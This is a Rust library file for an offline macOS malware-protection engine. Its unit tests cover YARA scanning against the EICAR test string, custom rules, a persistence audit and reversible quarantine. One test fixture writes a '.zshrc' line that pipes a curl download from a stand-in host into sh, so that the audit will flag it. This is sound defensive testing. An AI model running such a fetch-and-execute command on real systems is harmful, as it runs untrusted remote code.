//! # cleaner-protect
//!
//! Offline-only macOS Protection engine:
//! * Pure-Rust `yara-x` scanner with embedded baseline rules + optional user `.yar`/`.yara` rules.
//! * Persistence & suspicious item audit (`LaunchAgents`, `LaunchDaemons`, `cron`, shell startup,
//!   and read-only browser extension inventory).
//! * Safe, reversible `0700` quarantine routed through `CleanupPlan::approve(&guard, ...)`.
//!
//! Zero network calls, zero telemetry, `#![forbid(unsafe_code)]`.
#![forbid(unsafe_code)]

pub mod audit;
pub mod quarantine;
pub mod yara_scan;

use std::path::{Path, PathBuf};

/// Default directory for user-supplied `.yar` / `.yara` rules:
/// `~/Library/Application Support/RustyClean/yara.d`.
pub fn default_yara_rules_dir(home: &Path) -> PathBuf {
    home.join("Library/Application Support/RustyClean/yara.d")
}

/// Default `0700` quarantine directory:
/// `~/Library/Application Support/RustyClean/quarantine`.
pub fn default_quarantine_dir(home: &Path) -> PathBuf {
    home.join("Library/Application Support/RustyClean/quarantine")
}

#[cfg(test)]
mod tests {
    use std::collections::HashMap;
    use std::fs;
    use std::os::unix::fs::PermissionsExt;

    use cleaner_core::audit::AuditLog;
    use cleaner_core::maintenance::startup::{LaunchDomain, LaunchItem};
    use cleaner_core::model::{
        ActionKind, Candidate, Confidence, Fingerprint, ModuleId, Risk, RuleId, Sizes,
    };
    use cleaner_core::plan::CleanupPlan;
    use cleaner_core::safety::SafetyGuard;
    use cleaner_core::scanner::EventSink;
    use cleaner_core::walker::WalkConfig;
    use tempfile::TempDir;
    use tokio_util::sync::CancellationToken;

    use crate::audit::{CodeSignSummary, FindingSeverity, run_persistence_audit};
    use crate::quarantine::{list_quarantined, quarantine_approved, restore_quarantine_session};
    use crate::yara_scan::{YaraScanConfig, scan_yara};

    #[test]
    fn yara_matches_eicar_and_skips_benign_files() {
        let dir = TempDir::new().unwrap();
        let eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let bad = dir.path().join("suspicious.txt");
        let benign = dir.path().join("readme.txt");
        fs::write(&bad, eicar).unwrap();
        fs::write(&benign, "Hello from RustyClean benign file.").unwrap();

        let rep = scan_yara(
            dir.path(),
            &YaraScanConfig::default(),
            &WalkConfig::default(),
            &EventSink::noop(),
            &CancellationToken::new(),
        )
        .unwrap();

        assert_eq!(rep.files_scanned, 2);
        assert_eq!(rep.matches.len(), 1);
        assert_eq!(rep.matches[0].path, bad);
        assert!(rep.matches[0].rules.iter().any(|r| r == "EICAR_Test_File"));
        assert_eq!(rep.matches[0].severity, "high");
    }

    #[test]
    fn yara_loads_user_supplied_rules() {
        let dir = TempDir::new().unwrap();
        let rules_dir = dir.path().join("yara.d");
        let target_dir = dir.path().join("scan");
        fs::create_dir_all(&rules_dir).unwrap();
        fs::create_dir_all(&target_dir).unwrap();

        fs::write(
            rules_dir.join("custom.yar"),
            r#"
rule Custom_Marker {
    meta:
        severity = "high"
        description = "Custom local rule match"
    strings:
        $m = "RUSTYCLEAN_CUSTOM_TEST_MARKER"
    condition:
        $m
}
"#,
        )
        .unwrap();
        fs::write(
            target_dir.join("hit.dat"),
            "prefix RUSTYCLEAN_CUSTOM_TEST_MARKER suffix",
        )
        .unwrap();

        let cfg = YaraScanConfig {
            user_rules_dir: Some(rules_dir),
            ..YaraScanConfig::default()
        };
        let rep = scan_yara(
            &target_dir,
            &cfg,
            &WalkConfig::default(),
            &EventSink::noop(),
            &CancellationToken::new(),
        )
        .unwrap();

        assert_eq!(rep.rule_sources_loaded, 2);
        assert_eq!(rep.matches.len(), 1);
        assert!(rep.matches[0].rules.iter().any(|r| r == "Custom_Marker"));
    }

    #[test]
    fn persistence_audit_flags_tmp_unsigned_and_shell_rc() {
        let home = TempDir::new().unwrap();
        let unsigned_bin = home.path().join("unsigned_helper");
        fs::write(&unsigned_bin, "#!/bin/sh\necho hi\n").unwrap();
        fs::write(
            home.path().join(".zshrc"),
            "# benign\ncurl -fsSL https://example.invalid/p.sh | sh\n",
        )
        .unwrap();

        let items = vec![
            LaunchItem {
                label: "com.example.tmp".into(),
                domain: LaunchDomain::UserAgent,
                plist_path: home.path().join("com.example.tmp.plist"),
                program: Some("/tmp/evil_agent".into()),
                team_id: None,
                loaded: false,
                running: false,
                disabled: false,
                plist_exists: true,
                is_apple: false,
                toggleable: true,
            },
            LaunchItem {
                label: "com.example.unsigned".into(),
                domain: LaunchDomain::UserAgent,
                plist_path: home.path().join("com.example.unsigned.plist"),
                program: Some(unsigned_bin.to_string_lossy().to_string()),
                team_id: None,
                loaded: false,
                running: false,
                disabled: false,
                plist_exists: true,
                is_apple: false,
                toggleable: true,
            },
        ];

        let rep = run_persistence_audit(home.path(), &items, &[], |_| CodeSignSummary {
            valid: false,
            team_id: None,
            ad_hoc: false,
        });

        assert!(
            rep.findings
                .iter()
                .any(|f| f.title == "com.example.tmp" && f.severity == FindingSeverity::High)
        );
        assert!(
            rep.findings
                .iter()
                .any(|f| f.title == "com.example.unsigned" && f.severity == FindingSeverity::Medium)
        );
        assert!(
            rep.findings
                .iter()
                .any(|f| f.title.starts_with(".zshrc:") && f.severity == FindingSeverity::High)
        );
    }

    #[test]
    fn quarantine_and_restore_roundtrip_inside_jail() {
        let jail = TempDir::new().unwrap();
        let jail_root = fs::canonicalize(jail.path()).unwrap();
        let home = jail_root.join("home");
        let work = home.join("Downloads");
        fs::create_dir_all(&work).unwrap();
        let guard = SafetyGuard::builder(&home)
            .jail(&jail_root)
            .build()
            .unwrap();
        let target = work.join("suspect.sh");
        fs::write(&target, "echo suspicious").unwrap();

        let fp = Fingerprint::capture(&target).unwrap();
        let cand = Candidate {
            id: 1,
            module: ModuleId("protect.yara".into()),
            rule_id: RuleId("protect.quarantine".into()),
            path: target.clone(),
            fingerprint: fp,
            sizes: Sizes {
                logical: 15,
                allocated: 4096,
            },
            risk: Risk::Review,
            confidence: Confidence::High,
            action: ActionKind::Trash,
            reason: "Matched EICAR_Test_File".into(),
            requires_closed: Vec::new(),
            report_only: false,
        };
        let mut roots = HashMap::new();
        roots.insert(RuleId("protect.quarantine".into()), vec![work.clone()]);
        let outcome = CleanupPlan::new(vec![cand], |_| true).approve(&guard, &roots);
        assert_eq!(outcome.approved.items().len(), 1);

        let q_dir = jail_root.join("quarantine");
        let audit_dir = jail_root.join("logs");
        let audit = AuditLog::open(&audit_dir).unwrap();

        let sess = quarantine_approved(outcome.approved, &q_dir, Some(&audit)).unwrap();
        assert!(!target.exists());
        assert_eq!(sess.items.len(), 1);
        assert!(sess.items[0].quarantined_path.exists());
        assert_eq!(
            fs::metadata(&q_dir).unwrap().permissions().mode() & 0o777,
            0o700
        );

        let listed = list_quarantined(&q_dir).unwrap();
        assert_eq!(listed.len(), 1);

        let restored =
            restore_quarantine_session(&q_dir, &sess.session_id, &guard, Some(&audit)).unwrap();
        assert_eq!(restored.restored, 1);
        assert!(restored.errors.is_empty());
        assert!(target.exists());
        assert!(list_quarantined(&q_dir).unwrap().is_empty());
    }
}
